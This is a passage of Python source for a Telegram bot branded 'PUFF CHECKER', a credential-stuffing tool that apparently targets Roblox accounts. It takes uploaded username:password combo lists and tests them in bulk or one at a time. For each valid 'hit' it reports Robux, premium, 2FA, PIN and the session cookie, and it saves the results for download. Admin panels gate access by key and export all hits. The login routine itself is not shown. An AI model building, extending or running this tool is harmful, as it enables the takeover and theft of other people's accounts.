    sess["session_id"] = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")

    sent = await q.message.reply_text(
        _live_ui(sess),
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("⏹ Stop Check", callback_data="stop_check")]
        ]),
    )
    sess["msg_id"]  = sent.message_id
    sess["chat_id"] = sent.chat_id

    asyncio.create_task(
        _checker_engine(ctx.application, uid, sent.chat_id, sent.message_id, sess)
    )

async def cb_stop_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    sess = active_sessions.get(uid)
    if sess and sess["running"]:
        sess["stop_flag"] = True
        await q.answer("⏹ Stop signal sent.", show_alert=True)
    else:
        await q.answer("⚠️ No active check.", show_alert=True)

# ══════════════════════════════════════════════════════════════════════════════
# SINGLE CHECK — interactive username:password entry
# ══════════════════════════════════════════════════════════════════════════════
async def cb_single_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return ConversationHandler.END
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True)
        return ConversationHandler.END

    await q.edit_message_text(
        "🎯 *SINGLE CHECK*\n\nSend `username:password` to check one account.\n\n"
        "Or send username only → bot will ask for password next.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb(),
    )
    return ST_SINGLE_CHECK_USER

async def handle_single_check_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid  = update.effective_user.id
    text = update.message.text.strip()

    if not await gate(update, ctx): return ConversationHandler.END

    if ":" in text:
        username, _, password = text.partition(":")
        ctx.user_data["single_user"] = username
        ctx.user_data["single_pass"] = password
        return await _run_single_check(update, ctx)

    # Only username — ask for password
    ctx.user_data["single_user"] = text
    await update.message.reply_text(
        f"🔑 Enter password for `{text}`:",
        parse_mode=ParseMode.MARKDOWN,
    )
    return ST_SINGLE_CHECK_PASS

async def handle_single_check_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    ctx.user_data["single_pass"] = update.message.text.strip()
    return await _run_single_check(update, ctx)

async def _run_single_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid      = update.effective_user.id
    username = ctx.user_data.get("single_user", "")
    password = ctx.user_data.get("single_pass", "")

    pending = await update.message.reply_text(
        f"🎯 Checking `{username}` ...",
        parse_mode=ParseMode.MARKDOWN,
    )

    connector = aiohttp.TCPConnector(ssl=False)
    http      = aiohttp.ClientSession(connector=connector)
    try:
        result = await _check_one(http, username, password)
    finally:
        await http.close()
        await connector.close()

    status = result.get("status", "ERROR")

    if status == "HIT":
        lines = [
            "✅ *HIT — ACCOUNT VALID*",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"👤 User:    `{result.get('username')}`",
            f"🔑 Pass:    `{password}`",
            f"💰 Robux:  `{result.get('robux', 0)}`",
            f"⭐ Premium: `{result.get('premium')}`",
            f"🔒 2FA:    `{result.get('2fa')}`",
            f"📌 PIN:    `{result.get('pin')}`",
            f"📅 Created: `{result.get('created', 'unknown')}`",
            f"🚫 Banned: `{result.get('banned')}`",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"`{result.get('cookie', '')[:60]}...`",
        ]
        text = "\n".join(lines)
        # Save hit to session
        sess = _get_session(uid)
        sess["hits"].append(result)
        _write_hit(uid, sess["session_id"], result)
        async with _state_lock:
            global_stats["total_hits"]  += 1
            global_stats["today_hits"]  += 1
    elif status == "2FA":
        text = f"🔒 *2FA LOCKED*\n`{username}:{password}`\nAccount exists but 2FA is active."
    elif status == "DEAD":
        text = f"❌ *DEAD*\n`{username}:{password}`\nInvalid credentials."
    else:
        text = f"⚠️ *ERROR*\n`{username}:{password}`\n`{result.get('reason','unknown')}`"

    await pending.edit_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=main_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# GET HITS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_get_hits(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return

    sess = _get_session(uid)
    out  = _session_output_dir(uid, sess["session_id"]) / "hits.txt"

    if not out.exists() or out.stat().st_size == 0:
        await q.message.reply_text("📭 No hits in current session.")
        return

    await q.message.reply_document(
        document=InputFile(out, filename="hits.txt"),
        caption=f"✅ {len(sess['hits'])} hit(s) — PUFF CHECKER",
    )

# ══════════════════════════════════════════════════════════════════════════════
# MY STATS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_my_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    sess    = _get_session(uid)
    elapsed = int(time.time()) - sess.get("start_ts", int(time.time()))
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01)) if sess["checked"] else 0

    text = (
        "📊 *MY SESSION STATS*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:    `{len(sess['hits'])}`\n"
        f"❌ Dead:    `{sess['dead']}`\n"
        f"🔒 Locked: `{sess['locked']}`\n"
        f"⚠️ Errors:  `{sess['errors']}`\n"
        f"📋 Checked: `{sess['checked']}/{sess['total']}`\n"
        f"⚡ CPM avg: `{cpm_avg}`\n"
        f"▶️ Running: `{sess['running']}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━"
    )
    await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=back_kb())

# ══════════════════════════════════════════════════════════════════════════════
# CLEAR SESSION
# ══════════════════════════════════════════════════════════════════════════════
async def cb_clear_session(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    sess = _get_session(uid)
    if sess["running"]:
        sess["stop_flag"] = True
    active_sessions[uid] = _init_session(uid)
    await q.edit_message_text(
        "🗑 *Session cleared.* Upload a new combo to start fresh.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# §11  ANNOUNCEMENTS
# ══════════════════════════════════════════════════════════════════════════════
def _unseen_announce_count(uid: int) -> int:
    last = user_seen_announcements.get(uid, 0)
    return max(0, len(announcement_history) - last)

async def cb_announcements(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    user_seen_announcements[uid] = len(announcement_history)

    if not announcement_history:
        await q.edit_message_text(
            "📣 *Announcements*\n\nNothing posted yet.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=back_kb(),
        )
        return

    recent = announcement_history[-5:][::-1]
    lines  = ["📣 *Latest Announcements*\n"]
    for ann in recent:
        ts  = datetime.fromtimestamp(ann["timestamp"], tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        lines.append(f"🕐 `{ts}`\n{ann['text']}\n")

    await q.edit_message_text(
        "\n".join(lines),
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# HELP
# ══════════════════════════════════════════════════════════════════════════════
async def cb_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    text = (
        "ℹ️ *PUFF CHECKER — HELP*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "📂 *Upload Combo* — Send .txt or paste username:password lines\n"
        "▶️ *Start Check* — Begin checking loaded combos\n"
        "⏹ *Stop Check* — Halt the current check\n"
        "🎯 *Single Check* — Check one account interactively\n"
        "📥 *Get Hits* — Download hits.txt for current session\n"
        "📊 *My Stats* — View session statistics\n"
        "🗑 *Clear Session* — Reset everything\n"
        "📣 *Announcements* — View latest admin posts\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Workers: `{THREADS}` | Timeout: `{TIMEOUT_S}s` | "
        f"Max combo: `{MAX_COMBO:,}`"
    )
    await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=back_kb())

async def cb_back_main(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    ctx.user_data.pop("awaiting_combo", None)
    unseen = _unseen_announce_count(uid)
    badge  = f" (📣 {unseen} new)" if unseen else ""
    await q.edit_message_text(
        f"🔫 *PUFF CHECKER*{badge}\n\nSelect an option:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# /menu
# ══════════════════════════════════════════════════════════════════════════════
async def cmd_menu(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await update.message.reply_text("🔑 Enter key first: /start"); return
    unseen = _unseen_announce_count(uid)
    badge  = f" (📣 {unseen} new)" if unseen else ""
    await update.message.reply_text(
        f"🔫 *PUFF CHECKER*{badge}",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# /admin
# ══════════════════════════════════════════════════════════════════════════════
async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("🚫 Admin only."); return
    await update.message.reply_text(
        "🔧 *ADMIN PANEL*",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )

async def cb_admin_panel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not is_admin(uid):
        await q.answer("🚫 Admin only.", show_alert=True); return
    await q.edit_message_text(
        "🔧 *ADMIN PANEL*",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# §4  ACTIVE USERS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_active(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    rows   = []
    active = [(uid, s) for uid, s in active_sessions.items() if s.get("running")]
    if not active:
        body = "🔴 No active checkers."
    else:
        for uid, s in active:
            elapsed  = int(time.time()) - s.get("start_ts", int(time.time()))
            em, es   = elapsed // 60, elapsed % 60
            username = f"ID:{uid}"
            rows.append(
                f"🟢 {username} | Combo: {s['total']} | "
                f"Hits: {len(s['hits'])} | CPM: {s['cpm']} | "
                f"Running: {em}m{es:02d}s"
            )
        body = "\n".join(rows)

    text = f"👥 *Active Checkers ({len(active)})*\n━━━━━━━━━━━━━━━━\n{body}"
    await q.edit_message_text(
        text, parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Refresh", callback_data="adm_active"),
             InlineKeyboardButton("🔙 Back",    callback_data="adm_back")],
        ]),
    )

# ══════════════════════════════════════════════════════════════════════════════
# §13  GLOBAL STATS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_gstats(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    _reset_today_if_needed()
    total_users = len(authorized_users) + len(banned_users)
    text = (
        "📊 *PUFF CHECKER — GLOBAL STATS*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Total Users:       `{total_users}`\n"
        f"Authorized:        `{len(authorized_users)}`\n"
        f"Banned:            `{len(banned_users)}`\n"
        f"Active Now:        `{sum(1 for s in active_sessions.values() if s.get('running'))}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"All-time Checks:   `{global_stats['total_checks']:,}`\n"
        f"All-time Hits:     `{global_stats['total_hits']:,}`\n"
        f"All-time Dead:     `{global_stats['total_dead']:,}`\n"
        f"CPM Peak:          `{global_stats['cpm_peak']:,}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Today Checks:      `{global_stats['today_checks']:,}`\n"
        f"Today Hits:        `{global_stats['today_hits']:,}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    await q.edit_message_text(
        text, parse_mode=ParseMode.MARKDOWN,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("🔄 Refresh", callback_data="adm_gstats"),
             InlineKeyboardButton("🔙 Back",    callback_data="adm_back")],
        ]),
    )

def _reset_today_if_needed() -> None:
    today = datetime.now(timezone.utc).date().isoformat()
    if global_stats.get("today_date") != today:
        global_stats["today_date"]   = today
        global_stats["today_checks"] = 0
        global_stats["today_hits"]   = 0

# ══════════════════════════════════════════════════════════════════════════════
# §5  BAN USER (permanent)
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_ban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🚫 *BAN USER*\n\nSend the user ID to ban:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_BAN_ID

async def adm_ban_get_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        ctx.user_data["ban_target"] = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID. Send a number.")
        return ST_ADMIN_BAN_ID
    await update.message.reply_text(
        "📝 Send ban reason (or type `skip`):",
        parse_mode=ParseMode.MARKDOWN,
    )
    return ST_ADMIN_BAN_REASON

async def adm_ban_get_reason(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    target = ctx.user_data.get("ban_target")
    reason = update.message.text.strip()
    if reason.lower() == "skip":
        reason = "No reason provided"

    admin_uid = update.effective_user.id
    async with _state_lock:
        banned_users[target] = {
            "reason": reason, "banned_by": admin_uid, "timestamp": _now_ts(),
        }
        authorized_users.discard(target)
        # Kill active session
        sess = active_sessions.get(target)
        if sess:
            sess["stop_flag"] = True

    save_banned(); save_auth()

    try:
        await ctx.bot.send_message(target, "🚫 You have been banned from PUFF CHECKER.")
    except TelegramError:
        pass

    await update.message.reply_text(
        f"✅ User `{target}` banned.\nReason: {reason}",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §6  TEMP BAN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_tempban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "⏱ *TEMP BAN*\n\nSend user ID:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_TEMPBAN_ID

async def adm_tempban_get_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        ctx.user_data["tempban_target"] = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
        return ST_ADMIN_TEMPBAN_ID
    await update.message.reply_text(
        "⏱ Duration? (e.g. `1h`, `30m`, `7d`, `90s`)",
        parse_mode=ParseMode.MARKDOWN,
    )
    return ST_ADMIN_TEMPBAN_DUR

async def adm_tempban_get_dur(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    secs = parse_duration(update.message.text.strip())
    if not secs:
        await update.message.reply_text("❌ Invalid duration. Use `1h`, `30m`, `7d`.")
        return ST_ADMIN_TEMPBAN_DUR
    ctx.user_data["tempban_secs"] = secs
    await update.message.reply_text("📝 Reason (or `skip`):")
    return ST_ADMIN_TEMPBAN_REASON

async def adm_tempban_get_reason(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    target  = ctx.user_data.get("tempban_target")
    secs    = ctx.user_data.get("tempban_secs", 3600)
    reason  = update.message.text.strip()
    if reason.lower() == "skip":
        reason = "No reason provided"
    expires = _now_ts() + secs
    admin_uid = update.effective_user.id

    async with _state_lock:
        temp_bans[target] = {
            "expires_at": expires, "reason": reason, "banned_by": admin_uid,
        }
        sess = active_sessions.get(target)
        if sess:
            sess["stop_flag"] = True

    save_temp_bans()
    dt = datetime.fromtimestamp(expires, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")

    try:
        await ctx.bot.send_message(target, f"⏱ You are temporarily banned. Expires: {dt}")
    except TelegramError:
        pass

    await update.message.reply_text(
        f"✅ User `{target}` temp-banned until {dt}.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §7  UNBAN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_unban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "✅ *UNBAN USER*\n\nSend user ID to unban:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_UNBAN_ID

async def adm_unban_get_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID.")
        return ST_ADMIN_UNBAN_ID

    async with _state_lock:
        banned_users.pop(target, None)
        temp_bans.pop(target, None)

    save_banned(); save_temp_bans()

    await update.message.reply_text(
        f"✅ User `{target}` unbanned. They must re-enter the key.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §8  DEAUTH
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_deauth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🔓 *DEAUTH USER*\n\nSend user ID to deauthorize:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_DEAUTH_ID

async def adm_deauth_get_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID.")
        return ST_ADMIN_DEAUTH_ID

    async with _state_lock:
        authorized_users.discard(target)

    save_auth()
    await update.message.reply_text(
        f"✅ User `{target}` deauthorized. Not banned — must re-enter key.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §9  USER LIST (paginated)
# ══════════════════════════════════════════════════════════════════════════════
PAGE_SIZE = 10

def _build_user_list_page(page: int, filt: str = "all") -> tuple[str, InlineKeyboardMarkup]:
    all_ids = set(authorized_users) | set(banned_users.keys()) | set(temp_bans.keys())
    rows    = []
    for uid in sorted(all_ids):
        if filt == "active"     and not (active_sessions.get(uid, {}).get("running")): continue
        if filt == "banned"     and uid not in banned_users:                            continue
        if filt == "authorized" and uid not in authorized_users:                        continue

        status = "🔴 Banned" if uid in banned_users else \
                 ("⏱ Temp" if uid in temp_bans else \
                 ("🟢 Active" if active_sessions.get(uid, {}).get("running") else "🔵 Auth"))
        rows.append(f"{uid} | {status}")

    total  = len(rows)
    pages  = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page   = max(0, min(page, pages - 1))
    chunk  = rows[page * PAGE_SIZE : (page + 1) * PAGE_SIZE]
    body   = "\n".join(chunk) if chunk else "No users."
    text   = f"📋 *User List* (page {page+1}/{pages}) [{filt}]\n━━━━━━━━━━━━━━━━\n`{body}`"

    nav = []
    if page > 0:         nav.append(InlineKeyboardButton("◀️ Prev", callback_data=f"adm_userlist_{page-1}_{filt}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("▶️ Next", callback_data=f"adm_userlist_{page+1}_{filt}"))

    filters_row = [
        InlineKeyboardButton("All",        callback_data="adm_userlist_0_all"),
        InlineKeyboardButton("Active",     callback_data="adm_userlist_0_active"),
        InlineKeyboardButton("Banned",     callback_data="adm_userlist_0_banned"),
        InlineKeyboardButton("Authorized", callback_data="adm_userlist_0_authorized"),
    ]
    kb = InlineKeyboardMarkup([filters_row, nav, [InlineKeyboardButton("🔙 Back", callback_data="adm_back")]])
    return text, kb

async def cb_adm_userlist(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    parts = q.data.split("_")  # adm_userlist_{page}_{filter}
    page  = int(parts[2]) if len(parts) > 2 else 0
    filt  = parts[3]           if len(parts) > 3 else "all"

    text, kb = _build_user_list_page(page, filt)
    await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)

# ══════════════════════════════════════════════════════════════════════════════
# §10  USER INFO
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_userinfo(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🕵️ *USER INFO*\n\nSend user ID:",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_USERINFO_ID

async def adm_userinfo_get_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID.")
        return ST_ADMIN_USERINFO_ID

    sess    = active_sessions.get(target, {})
    running = sess.get("running", False)
    combo_r = len(sess.get("combo", []))
    hits_c  = len(sess.get("hits", []))

    ban_entry  = banned_users.get(target)
    tban_entry = temp_bans.get(target)
    tban_str   = "None"
    if tban_entry:
        dt = datetime.fromtimestamp(tban_entry["expires_at"], tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        tban_str = f"Until {dt}"

    status_str = "🔴 Banned" if ban_entry else \
                 ("⏱ Temp Banned" if tban_entry else \
                 ("🟢 Authorized" if target in authorized_users else "⚪ Unknown"))

    text = (
        f"👤 *User Info — `{target}`*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Status:       {status_str}\n"
        f"Key Attempts: `{key_attempts.get(target, 0)}`\n"
        f"Active Now:   `{'▶️ Yes — ' + str(combo_r) + ' remaining' if running else '⏹ No'}`\n"
        f"Session Hits: `{hits_c}`\n"
        f"Temp Ban:     `{tban_str}`\n"
        f"Ban Reason:   `{ban_entry.get('reason', 'N/A') if ban_entry else 'N/A'}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🚫 Ban",      callback_data=f"adm_ban"),
         InlineKeyboardButton("⏱ Temp Ban",  callback_data=f"adm_tempban"),
         InlineKeyboardButton("🔓 Deauth",   callback_data=f"adm_deauth")],
        [InlineKeyboardButton("🔙 Back",     callback_data="adm_back")],
    ])
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §11  ADMIN ANNOUNCE
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_announce(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "📣 *ANNOUNCE*\n\nSend message (text, photo+caption, or video+caption):",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_ANNOUNCE

async def adm_announce_receive(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    msg = update.message
    if msg.photo:
        ctx.user_data["ann_type"]     = "photo"
        ctx.user_data["ann_media_id"] = msg.photo[-1].file_id
        ctx.user_data["ann_text"]     = msg.caption or ""
    elif msg.video:
        ctx.user_data["ann_type"]     = "video"
        ctx.user_data["ann_media_id"] = msg.video.file_id
        ctx.user_data["ann_text"]     = msg.caption or ""
    else:
        ctx.user_data["ann_type"]     = "text"
        ctx.user_data["ann_media_id"] = None
        ctx.user_data["ann_text"]     = msg.text or ""

    preview = ctx.user_data["ann_text"][:200]
    await msg.reply_text(
        f"📣 *Preview:*\n\n{preview}\n\nSend to all users?",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=confirm_kb("adm_announce_confirm", "adm_back"),
    )
    return ST_ADMIN_ANNOUNCE_CONFIRM

async def cb_adm_announce_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()

    ann = {
        "id":         len(announcement_history) + 1,
        "text":       ctx.user_data.get("ann_text", ""),
        "media_type": ctx.user_data.get("ann_type", "text"),
        "media_id":   ctx.user_data.get("ann_media_id"),
        "sent_by":    q.from_user.id,
        "timestamp":  _now_ts(),
    }
    announcement_history.append(ann)
    save_announces()

    # Broadcast
    sent_ok = 0
    failed  = 0
    errors_ids: list[int] = []

    for uid in list(authorized_users):
        try:
            if ann["media_type"] == "photo":
                await ctx.bot.send_photo(uid, ann["media_id"], caption=ann["text"])
            elif ann["media_type"] == "video":
                await ctx.bot.send_video(uid, ann["media_id"], caption=ann["text"])
            else:
                await ctx.bot.send_message(uid, f"📣 *Announcement*\n\n{ann['text']}", parse_mode=ParseMode.MARKDOWN)
            sent_ok += 1
        except TelegramError:
            failed += 1
            errors_ids.append(uid)

    if errors_ids:
        _atomic_write(Path("announce_errors.json"), errors_ids)

    await q.edit_message_text(
        f"📣 Sent to `{sent_ok}` users. Failed: `{failed}`",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §12  CHECK LOGS (paginated)
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_logs(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    parts = q.data.split("_")  # adm_logs_{page}
    page  = int(parts[2]) if len(parts) > 2 else 0

    # Collect all session log files
    all_logs = sorted(LOGS_DIR.rglob("*.json"), key=lambda p: p.stat().st_mtime, reverse=True)
    total  = len(all_logs)
    pages  = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page   = max(0, min(page, pages - 1))
    chunk  = all_logs[page * PAGE_SIZE : (page + 1) * PAGE_SIZE]

    rows = []
    for lf in chunk:
        try:
            d = json.loads(lf.read_text())
            rows.append(
                f"UID:{d.get('user_id')} | "
                f"Hits:{d.get('hits')} | Dead:{d.get('dead')} | "
                f"CPM:{d.get('cpm_avg')} | {d.get('session_id','')}"
            )
        except Exception:
            rows.append(str(lf.name))

    body = "\n".join(rows) if rows else "No logs."
    text = f"📜 *Check Logs* (page {page+1}/{pages})\n━━━━━━━━━━━━━━━━\n`{body}`"

    nav = []
    if page > 0:         nav.append(InlineKeyboardButton("◀️ Prev", callback_data=f"adm_logs_{page-1}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("▶️ Next", callback_data=f"adm_logs_{page+1}"))
    kb = InlineKeyboardMarkup([nav, [InlineKeyboardButton("🔙 Back", callback_data="adm_back")]])
    await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)

# ══════════════════════════════════════════════════════════════════════════════
# §14  REGEN KEY
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_regenkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    await q.edit_message_text(
        "🔑 *REGEN KEY*\n\nSend new key (plaintext — will be hashed):",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb("adm_back"),
    )
    return ST_ADMIN_REGEN_KEY

async def adm_regenkey_receive(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    global runtime_key_hash
    new_key  = update.message.text.strip()
    new_hash = sha256(new_key)

    runtime_key_hash = new_hash
    _atomic_write(CONFIG_FILE, {"KEY_HASH": new_hash})

    async with _state_lock:
        authorized_users.clear()
    save_auth()

    await update.message.reply_text(
        f"✅ Key updated. All users deauthorized.\nNew hash: `{new_hash}`",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §15  EXPORT ALL HITS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_exporthits(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    all_hits = []
